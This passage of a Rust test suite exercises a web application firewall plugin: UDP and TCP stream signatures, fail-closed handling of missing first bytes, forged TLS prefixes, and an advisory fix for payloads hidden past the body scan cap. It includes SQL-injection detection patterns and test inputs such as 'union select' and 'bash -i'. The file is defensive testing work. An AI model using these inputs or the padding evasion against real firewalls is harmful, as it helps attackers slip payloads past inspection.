    // An enforced UDP hit drops the datagram AND records a `blocked` action with
    // a block reason, so the drop is not silent in the transaction log.
    let plugin = sig_waf("enforce");
    let meta = std::sync::Mutex::new(ferrum_edge::plugins::MetadataMap::default());
    let mut ctx = udp_ctx(b"q=1 union select 1", StreamBytesKind::PlaintextWire);
    ctx.metadata_sink = Some(UdpMetadataSink::new(&meta));

    let verdict = plugin.on_udp_datagram(&ctx).await;
    assert_eq!(verdict, UdpDatagramVerdict::Drop);

    let recorded = meta.lock().unwrap();
    assert_eq!(
        recorded.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    assert_eq!(
        recorded.get("waf.block_reason").map(String::as_str),
        Some("signature")
    );
    // An actual block carries `block_reason`, never the monitor-only would-block.
    assert!(!recorded.contains_key("waf.would_block_reason"));
}

#[tokio::test]
async fn stream_waf_udp_clean_datagram_records_no_metadata() {
    // No hit → nothing recorded, so clean UDP traffic does not pollute the
    // transaction summary with WAF fields.
    let plugin = sig_waf("monitor");
    let meta = std::sync::Mutex::new(ferrum_edge::plugins::MetadataMap::default());
    let mut ctx = udp_ctx(b"perfectly benign payload", StreamBytesKind::PlaintextWire);
    ctx.metadata_sink = Some(UdpMetadataSink::new(&meta));

    let verdict = plugin.on_udp_datagram(&ctx).await;
    assert_eq!(verdict, UdpDatagramVerdict::Forward);
    assert!(
        meta.lock().unwrap().is_empty(),
        "a clean datagram must record no metadata"
    );
}

#[tokio::test]
async fn stream_waf_udp_metadata_merges_across_datagrams_and_keeps_max_severity() {
    // A session sees many datagrams. Rule ids must accumulate (union) and the
    // recorded severity must be the highest seen — a later, lower-severity hit
    // must not erase the earlier rule id or downgrade the summary (regression for
    // the last-hit-wins behavior).
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "stream": {
            "signatures": [
                { "id": "HIGH-SQLI", "pattern": "(?i)union\\s+select", "severity": "high" },
                { "id": "LOW-PROBE", "pattern": "(?i)probe", "severity": "low" }
            ]
        }
    }))
    .unwrap();
    let meta = std::sync::Mutex::new(ferrum_edge::plugins::MetadataMap::default());
    let sink = UdpMetadataSink::new(&meta);

    // Datagram 1: high-severity hit.
    let mut c1 = udp_ctx(b"union select", StreamBytesKind::PlaintextWire);
    c1.metadata_sink = Some(sink);
    assert_eq!(
        plugin.on_udp_datagram(&c1).await,
        UdpDatagramVerdict::Forward
    );

    // Datagram 2: only a low-severity hit — must not downgrade severity or drop
    // the earlier rule id.
    let mut c2 = udp_ctx(b"probe", StreamBytesKind::PlaintextWire);
    c2.metadata_sink = Some(sink);
    assert_eq!(
        plugin.on_udp_datagram(&c2).await,
        UdpDatagramVerdict::Forward
    );

    let recorded = meta.lock().unwrap();
    let hits = recorded
        .get("waf.rule_hits")
        .map(String::as_str)
        .unwrap_or("");
    assert!(
        hits.contains("HIGH-SQLI"),
        "earlier rule id retained: {hits}"
    );
    assert!(
        hits.contains("LOW-PROBE"),
        "later rule id accumulated: {hits}"
    );
    assert_eq!(
        recorded.get("waf.severity").map(String::as_str),
        Some("high"),
        "severity must stay at the max seen, not downgrade to the later low hit"
    );
}

#[tokio::test]
async fn stream_waf_signature_fails_closed_when_plaintext_first_bytes_missing() {
    // A client that idles until the first-byte capture deadline must not be
    // allowed to send an unchecked malicious opening payload after relay start.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("first_bytes_unavailable")
    );
}

#[tokio::test]
async fn stream_waf_signature_fails_closed_when_decrypted_first_bytes_missing() {
    // The TLS-terminated branch: a `read_decrypted_first_bytes` timeout/EOF on a
    // `frontend_tls` proxy yields no application bytes while the transport stays
    // marked `DecryptedApp` (still L7-inspectable). That empty *consuming* read
    // must fail closed in enforce mode just like the plaintext peek, completing
    // the missing-first-bytes matrix.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::DecryptedApp);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("blocked"));
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("first_bytes_unavailable")
    );
}

#[tokio::test]
async fn stream_waf_signature_monitor_allows_but_records_when_first_bytes_missing() {
    let plugin = sig_waf("monitor");
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::DecryptedApp);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("monitored"));
    // Monitor mode never blocks, but the enforce-mode would-block must stay
    // explicitly countable for rollout assessment (no rule_hits to infer from).
    assert!(!md.contains_key("waf.block_reason"));
    assert_eq!(
        md.get("waf.would_block_reason").map(String::as_str),
        Some("first_bytes_unavailable")
    );
}

#[tokio::test]
async fn stream_waf_signature_missing_bytes_still_allows_encrypted_passthrough() {
    // Passthrough bytes are ciphertext and are not L7-inspectable; missing
    // ciphertext must not make stream signatures fail closed. Use
    // tcp_require_tls for passthrough transport-shape enforcement.
    let plugin = sig_waf("enforce");
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::EncryptedWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(sctx.metadata.is_none());
}

#[tokio::test]
async fn stream_waf_monitor_only_signatures_do_not_fail_closed_on_missing_bytes() {
    // A monitor-only signature set can no longer be constructed under `enforce`
    // (there is no reachable enforcement path), so exercise the same
    // missing-first-bytes invariant under `monitor`: when no configured
    // signature is enforce-action there is nothing to fail closed for, so missing bytes
    // must record nothing — not a block, not a would-block — instead of phantom
    // rejecting idle / server-first clients.
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "stream": {
            "signatures": [{
                "id": "STREAM-PROBE-1",
                "pattern": "(?i)union\\s+select",
                "severity": "medium",
                "action": "monitor"
            }]
        }
    }))
    .unwrap();
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    // No enforce-action signature could block, so nothing is recorded: not a
    // block, not a would-block.
    assert!(sctx.metadata.is_none());
}

#[tokio::test]
async fn stream_waf_mixed_signatures_still_fail_closed_on_missing_bytes() {
    // With at least one enforce-action signature configured, the hidden first
    // bytes could have matched it, so the missing-bytes path must still fail
    // closed under global `enforce` even though a monitor-action signature is
    // also present.
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": {
            "signatures": [
                { "id": "STREAM-PROBE-1", "pattern": "(?i)probe", "action": "monitor" },
                { "id": "STREAM-SQLI-1", "pattern": "(?i)union\\s+select", "action": "enforce" }
            ]
        }
    }))
    .unwrap();
    let mut sctx = stream_ctx_absent_kind(StreamBytesKind::PlaintextWire);

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("first_bytes_unavailable")
    );
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_fails_closed_when_no_bytes() {
    // A client that idles until the peek times out (no first bytes) must not
    // slip past a tcp_require_tls port and then send plaintext.
    let plugin = require_tls_waf("enforce");
    let mut sctx = stream_ctx_absent();

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(
        md.get("waf.block_reason").map(String::as_str),
        Some("tcp_require_tls")
    );
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_monitor_allows_but_records_when_no_bytes() {
    let plugin = require_tls_waf("monitor");
    let mut sctx = stream_ctx_absent();

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Continue));
    let md = sctx.metadata.as_ref().expect("metadata");
    assert_eq!(md.get("waf.action").map(String::as_str), Some("monitored"));
    assert!(!md.contains_key("waf.block_reason"));
    assert_eq!(
        md.get("waf.would_block_reason").map(String::as_str),
        Some("tcp_require_tls")
    );
}

#[tokio::test]
async fn stream_waf_tcp_require_tls_rejects_forged_tls_prefix() {
    // 0x16 0x03 0x01 record header but handshake type 0x02 (ServerHello), not
    // ClientHello (0x01) — a non-TLS client must not pass by prefixing the bytes.
    let plugin = require_tls_waf("enforce");
    let mut sctx = stream_ctx(
        &[0x16, 0x03, 0x01, 0x00, 0x10, 0x02, 0x00, 0x00, 0x0c],
        StreamBytesKind::PlaintextWire,
    );

    let result = plugin.on_stream_connect(&mut sctx).await;

    assert!(matches!(result, PluginResult::Reject { .. }));
}

#[tokio::test]
async fn stream_waf_disabled_signature_is_dropped() {
    let plugin = waf(json!({
        "mode": "enforce",
        "include_default_rules": false,
        "stream": {
            "signatures": [
                { "id": "ON", "pattern": "(?i)attack", "action": "enforce" },
                { "id": "OFF", "pattern": "(?i)union\\s+select", "action": "disabled" }
            ]
        }
    }))
    .unwrap();

    // Matches only the disabled signature → no block, no WAF event.
    let mut sctx = stream_ctx(b"id=1 union select 2", StreamBytesKind::PlaintextWire);
    assert!(matches!(
        plugin.on_stream_connect(&mut sctx).await,
        PluginResult::Continue
    ));
    assert!(
        sctx.metadata.is_none(),
        "disabled signature must not emit WAF events"
    );

    // The enabled signature still blocks.
    let mut sctx2 = stream_ctx(b"this is an attack", StreamBytesKind::PlaintextWire);
    assert!(matches!(
        plugin.on_stream_connect(&mut sctx2).await,
        PluginResult::Reject { .. }
    ));
}

#[test]
fn waf_stream_metadata_ownership_documentation_matches_stream_support() {
    // Regression for #2528: the canonical reserved-namespace note in
    // docs/plugins.md described the pre-stream implementation — claiming the
    // WAF runs only on HTTP-family protocols — even after TCP/UDP/DTLS
    // inspection started writing authoritative `waf.*` decision fields into
    // stream/session metadata for stream transaction summaries. Keep the
    // documented ownership contract aligned with the conditional stream
    // support so logging/schema authors do not treat stream `waf.*` values as
    // unavailable or non-authoritative.
    let docs = include_str!("../../../docs/waf.md");
    let note = docs
        .split("Reserved log-metadata namespace")
        .nth(1)
        .and_then(|rest| rest.split("\n\n").next())
        .expect("waf reserved-namespace note");

    // The stale contract must stay gone.
    assert!(
        !note.contains("the WAF runs only on HTTP-family protocols"),
        "reserved-namespace note regressed to the HTTP-only contract"
    );

    // The note documents conditional TCP/UDP/DTLS WAF support, the exact
    // stream decision fields, and the ownership difference between the
    // HTTP-family `clone_log_metadata` filter and direct stream/session
    // metadata.
    assert!(
        note.contains("TCP/UDP/DTLS"),
        "note must cover stream protocols"
    );
    for field in [
        "waf.rule_hits",
        "waf.target",
        "waf.severity",
        "waf.action",
        "waf.block_reason",
        "waf.would_block_reason",
    ] {
        assert!(
            note.contains(field),
            "note must document the stream metadata field `{field}`"
        );
    }
    assert!(
        note.contains("clone_log_metadata"),
        "note must explain the HTTP-family ownership filter"
    );
    assert!(
        note.contains("no equivalent ownership filter"),
        "note must state that stream logs have no equivalent ownership filter"
    );
}

#[test]
fn waf_custom_rule_path_regex_docs_match_unanchored_runtime() {
    // Regression for #2331: docs/plugins.md previously claimed custom-rule
    // `conditions.paths` used the same start-anchored `^(?:...)` wrapper as
    // `global_exemptions.paths`. Runtime, docs/waf.md, and OpenAPI keep rule
    // conditions operator-authored and unanchored. Pin the three surfaces so
    // the plugin guide cannot drift back to the exemption grammar.
    let waf_guide = include_str!("../../../docs/waf.md");
    let plugin_docs = waf_guide;
    let openapi = include_str!("../../../openapi.yaml");

    let custom_rule_table = plugin_docs
        .split("**Custom rule fields:**")
        .nth(1)
        .and_then(|rest| rest.split("`global_exemptions` supports").next())
        .expect("waf custom rule fields table");
    let conditions_row = custom_rule_table
        .lines()
        .find(|line| line.starts_with("| `conditions` |"))
        .expect("conditions row in custom rule fields table");
    let global_exemptions = plugin_docs
        .split("`global_exemptions` supports")
        .nth(1)
        .and_then(|rest| rest.split("```yaml").next())
        .expect("waf global_exemptions paragraph");

    assert!(
        !conditions_row.contains("wrapped as `^(?:regex)`"),
        "conditions.paths must not reuse the global-exemption anchor wrapper"
    );
    assert!(
        !conditions_row.contains("same exact / trailing-`*` prefix / `~` regex grammar"),
        "conditions.paths must not claim identical regex grammar to global_exemptions.paths"
    );
    assert!(
        conditions_row.contains("unanchored"),
        "conditions.paths must document unanchored regex matching"
    );
    assert!(
        conditions_row.contains("`is_match`"),
        "conditions.paths must mention Rust regex is_match semantics"
    );
    assert!(
        // The pipe is escaped because an unescaped one ends the table cell.
        conditions_row.contains(r"~^/admin(?:/\|$)"),
        "conditions.paths must include an explicit start-anchored example"
    );
    assert!(
        conditions_row.contains("`~api`")
            && conditions_row.contains("/api/users")
            && conditions_row.contains("/v1/api-keys"),
        "conditions.paths must include a floating-match example"
    );
    assert!(
        conditions_row.contains("Exact and prefix forms are unchanged"),
        "conditions.paths must keep exact/prefix behavior distinct from regex anchoring"
    );

    assert!(
        global_exemptions.contains("start-anchored"),
        "global_exemptions.paths must remain start-anchored"
    );
    assert!(
        global_exemptions.contains("wrapped as `^(?:regex)`"),
        "global_exemptions.paths must keep the implicit ^(?:...) wrapper"
    );
    assert!(
        global_exemptions.contains("unlike unanchored per-rule `conditions.paths`"),
        "global_exemptions.paths must distinguish unanchored rule conditions"
    );
    assert!(
        global_exemptions.contains("`~.*pattern`"),
        "global_exemptions.paths must keep the floating-match escape hatch"
    );

    assert!(
        waf_guide.contains("operator-authored regex")
            && waf_guide.contains("may match anywhere in the path")
            && waf_guide.contains("~^/api/"),
        "docs/waf.md must keep unanchored conditions.paths semantics"
    );
    assert!(
        waf_guide.contains("`~regex` is start-anchored (an implicit leading `^`)"),
        "docs/waf.md must keep start-anchored global_exemptions.paths semantics"
    );

    assert!(
        openapi.contains("operator-authored regex matched")
            && openapi.contains("regex conditions may match anywhere")
            && openapi.contains("`~regex` is a start-anchored regex"),
        "openapi.yaml must keep unanchored rule conditions and start-anchored exemptions"
    );
}

// ---------------------------------------------------------------------------
// GHSA-7jh9-fjqf-jcvf — a body that does not fit inside `max_scan_bytes` must
// not be forwarded past an enforcing body rule just because its scanned prefix
// was clean. `on_final_request_body_with_context` and `on_final_response_body`
// are the single protocol-shared final-body hooks, so H1/H2/H3 share exactly
// the decision exercised here.
// ---------------------------------------------------------------------------

/// `max_scan_bytes` used by the oversize-body tests. Small so the padding is
/// readable; the decision is a pure length comparison, so the cap size itself
/// carries no behavior.
const SCAN_CAP: usize = 16;

fn body_ctx() -> RequestContext {
    let mut ctx = ctx("POST", "/submit");
    ctx.headers
        .insert("content-type".into(), "application/json".into());
    ctx
}

/// `SCAN_CAP` benign bytes followed by `suffix`, i.e. the advisory's padding
/// strategy: a clean scanned prefix hiding a blocked payload past the cap.
fn padded_body(suffix: &str) -> Vec<u8> {
    let mut body = vec![b'a'; SCAN_CAP];
    body.extend_from_slice(suffix.as_bytes());
    body
}

fn enforcing_request_body_rule() -> serde_json::Value {
    json!({
        "id": "CUSTOM-REQ-BODY",
        "name": "request body marker",
        "category": "custom",
        "severity": "high",
        "target": "body_text",
        "match_kind": "contains",
        "pattern": "needle",
        "action": "enforce"
    })
}

fn monitor_request_body_rule() -> serde_json::Value {
    json!({
        "id": "CUSTOM-REQ-BODY",
        "name": "request body marker",
        "category": "custom",
        "severity": "high",
        "target": "body_text",
        "match_kind": "contains",
        "pattern": "needle",
        "action": "monitor"
    })
}

fn response_body_rule(action: &str) -> serde_json::Value {
    json!({
        "id": "CUSTOM-RESP-BODY",
        "name": "response body secret",
        "category": "custom",
        "severity": "high",
        "target": "response_body",
        "match_kind": "contains",
        "pattern": "secret",
        "action": action
    })
}

#[tokio::test]
async fn padded_request_body_suffix_fails_closed_by_default() {
    // The advisory repro: an enforced custom body rule, a body padded past
    // `max_scan_bytes`, and the blocked token in the unscanned suffix. Defaults
    // everywhere else — no `on_body_too_large` override.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "an unscannable body must not reach the backend under an enforcing body rule"
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
    assert_eq!(
        ctx.metadata.get("waf.body_too_large").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.body_too_large_target")
            .map(String::as_str),
        Some("request_body")
    );
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
    // Fixed-cardinality metadata only: no body bytes are ever recorded.
    assert!(
        ctx.metadata.values().all(|value| !value.contains("needle")),
        "WAF metadata must never carry body content"
    );
}

#[tokio::test]
async fn exact_boundary_request_body_is_fully_scanned() {
    // A body of exactly `max_scan_bytes` is completely inspected: it blocks on
    // the rule itself, not on size, and records no truncation.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();
    let mut body = vec![b'a'; SCAN_CAP - "needle".len()];
    body.extend_from_slice(b"needle");
    assert_eq!(body.len(), SCAN_CAP);

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &body)
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("rule")
    );
    assert!(!ctx.metadata.contains_key("waf.body_too_large"));
    assert!(!ctx.metadata.contains_key("waf.scan_truncated"));
}

#[tokio::test]
async fn exact_boundary_clean_request_body_is_not_truncated() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &[b'a'; SCAN_CAP])
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert!(!ctx.metadata.contains_key("waf.body_too_large"));
    assert!(!ctx.metadata.contains_key("waf.scan_truncated"));
    assert_eq!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("clean")
    );
}

#[tokio::test]
async fn one_byte_over_boundary_request_body_fails_closed() {
    // Immediately over the cap, with a clean prefix and no hidden payload at
    // all: the block is about unscannability, not about a match.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "reject_status_code": 422,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &[b'a'; SCAN_CAP + 1])
        .await;

    // The configured rejection shape is preserved, so the reject stays
    // protocol-appropriate for whichever frontend produced the request.
    assert!(matches!(
        result,
        PluginResult::Reject {
            status_code: 422,
            ..
        }
    ));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn builtin_body_rule_enforced_by_rule_modes_fails_closed_on_oversize_body() {
    // Same posture through the built-in pack rather than a custom rule.
    let plugin = waf(json!({
        "max_scan_bytes": SCAN_CAP,
        "rule_modes": { "FE-CMD-002": "enforce" }
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("bash -i"))
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn anomaly_scoring_fails_closed_on_oversize_request_body() {
    // Scoring can block on accumulated monitored hits, so an unscanned suffix
    // is a real enforcement gap even with no `action: enforce` rule.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "scoring": { "enabled": true, "block_threshold": 5 },
        "custom_rules": [monitor_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn scoped_enforcing_body_rule_only_fails_closed_when_conditions_match() {
    let mut rule = enforcing_request_body_rule();
    rule["conditions"] = json!({ "paths": ["/admin"] });
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [rule]
    }))
    .unwrap();

    let mut outside_scope = body_ctx();
    let outside_headers = outside_scope.headers.clone();
    let outside_result = plugin
        .on_final_request_body_with_context(
            &mut outside_scope,
            &outside_headers,
            &padded_body("needle"),
        )
        .await;
    assert!(matches!(outside_result, PluginResult::Continue));
    assert_eq!(
        outside_scope
            .metadata
            .get("waf.scan_truncated")
            .map(String::as_str),
        Some("true"),
        "an out-of-scope enforcing rule must not make unrelated routes block"
    );

    let mut in_scope = body_ctx();
    in_scope.path = "/admin".to_string();
    let in_scope_headers = in_scope.headers.clone();
    let in_scope_result = plugin
        .on_final_request_body_with_context(
            &mut in_scope,
            &in_scope_headers,
            &padded_body("needle"),
        )
        .await;
    assert!(matches!(in_scope_result, PluginResult::Reject { .. }));
    assert_eq!(
        in_scope
            .metadata
            .get("waf.block_reason")
            .map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn scoped_scoring_body_rule_only_fails_closed_when_conditions_match() {
    let mut rule = monitor_request_body_rule();
    rule["conditions"] = json!({ "methods": ["PUT"] });
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "scoring": { "enabled": true, "block_threshold": 5 },
        "custom_rules": [rule]
    }))
    .unwrap();

    let mut post = body_ctx();
    let post_headers = post.headers.clone();
    let post_result = plugin
        .on_final_request_body_with_context(&mut post, &post_headers, &padded_body("needle"))
        .await;
    assert!(matches!(post_result, PluginResult::Continue));
    assert_eq!(
        post.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true"),
        "scoring cannot block on a body rule whose conditions do not match"
    );

    let mut put = body_ctx();
    put.method = "PUT".to_string();
    let put_headers = put.headers.clone();
    let put_result = plugin
        .on_final_request_body_with_context(&mut put, &put_headers, &padded_body("needle"))
        .await;
    assert!(matches!(put_result, PluginResult::Reject { .. }));
    assert_eq!(
        put.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn request_wide_header_exemption_prevents_oversize_fail_closed_block() {
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "global_exemptions": {
            "header_present": { "x-waf-exempt": "trusted-hop-shared-secret" }
        },
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    ctx.headers.insert(
        "x-waf-exempt".to_string(),
        "trusted-hop-shared-secret".to_string(),
    );
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true"),
        "a request-wide rule exemption must not become an oversize block"
    );
}

#[tokio::test]
async fn monitor_only_body_rules_still_prefix_scan_oversize_request_body() {
    // No enforcing body policy: the oversize body is observed, not blocked.
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [monitor_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.body_too_large").map(String::as_str),
        Some("true")
    );
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
    assert_ne!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
}

#[tokio::test]
async fn default_builtin_pack_does_not_block_oversize_body() {
    // The stock config (built-ins, which are monitor-only unless opted in) must
    // not start rejecting large uploads because of the new default.
    let plugin = waf(json!({ "mode": "monitor", "max_scan_bytes": SCAN_CAP })).unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("bash -i"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
    assert_ne!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
}

#[tokio::test]
async fn monitor_mode_never_blocks_oversize_body_with_enforcing_rule() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.body_too_large").map(String::as_str),
        Some("true")
    );
    assert_ne!(
        ctx.metadata.get("waf.action").map(String::as_str),
        Some("blocked")
    );
}

#[tokio::test]
async fn scan_truncated_opt_out_preserves_prefix_only_inspection() {
    // The documented compatibility escape hatch: operators who accept
    // prefix-only inspection keep the pre-fix behavior verbatim.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "on_body_too_large": "scan_truncated",
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
        ctx.metadata.get("waf.scan_truncated").map(String::as_str),
        Some("true")
    );
}

#[tokio::test]
async fn explicit_block_still_rejects_oversize_body_without_enforcing_body_rule() {
    // `block` keeps its stricter meaning: it does not narrow to the
    // enforcing-policy predicate that `fail_closed` uses. Admission counts
    // `on_body_too_large: block` itself as the enforcement path, so a
    // monitor-only body rule is enough to enter the hook.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "on_body_too_large": "block",
        "custom_rules": [monitor_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn finalized_request_body_over_cap_fails_closed_despite_small_content_length() {
    // The final request-body hook decides on the exact backend-visible bytes, so
    // a transformer (or a lying `Content-Length`) that grows the body past the
    // cap is still governed — the declared length is never the input.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "custom_rules": [enforcing_request_body_rule()]
    }))
    .unwrap();
    let mut ctx = body_ctx();
    ctx.headers.insert("content-length".into(), "4".into());
    let headers = ctx.headers.clone();

    let result = plugin
        .on_final_request_body_with_context(&mut ctx, &headers, &padded_body("needle"))
        .await;

    assert!(matches!(result, PluginResult::Reject { .. }));
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
}

#[tokio::test]
async fn oversize_response_body_fails_closed_by_default() {
    // Backend-controlled disclosure content placed past the scan cap.
    let plugin = waf(json!({
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [response_body_rule("enforce")]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/report");
    let response_headers =
        HashMap::from([("content-type".to_string(), "application/json".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(
            &mut ctx,
            200,
            &response_headers,
            &padded_body("secret"),
        )
        .await;

    assert!(
        matches!(result, PluginResult::Reject { .. }),
        "an unscannable response must not be released under an enforcing response-body rule"
    );
    assert_eq!(
        ctx.metadata.get("waf.block_reason").map(String::as_str),
        Some("body_too_large")
    );
    assert_eq!(
        ctx.metadata
            .get("waf.body_too_large_target")
            .map(String::as_str),
        Some("response_body")
    );
}

#[tokio::test]
async fn monitor_only_response_body_rule_prefix_scans_oversize_response_body() {
    let plugin = waf(json!({
        "mode": "monitor",
        "include_default_rules": false,
        "max_scan_bytes": SCAN_CAP,
        "response_inspection": true,
        "response_body_inspection": true,
        "custom_rules": [response_body_rule("monitor")]
    }))
    .unwrap();
    let mut ctx = ctx("GET", "/report");
    let response_headers =
        HashMap::from([("content-type".to_string(), "application/json".to_string())]);

    let result = plugin
        .finalize_client_visible_response_body(
            &mut ctx,
            200,
            &response_headers,
            &padded_body("secret"),
        )
        .await;

    assert!(matches!(result, PluginResult::Continue));
    assert_eq!(
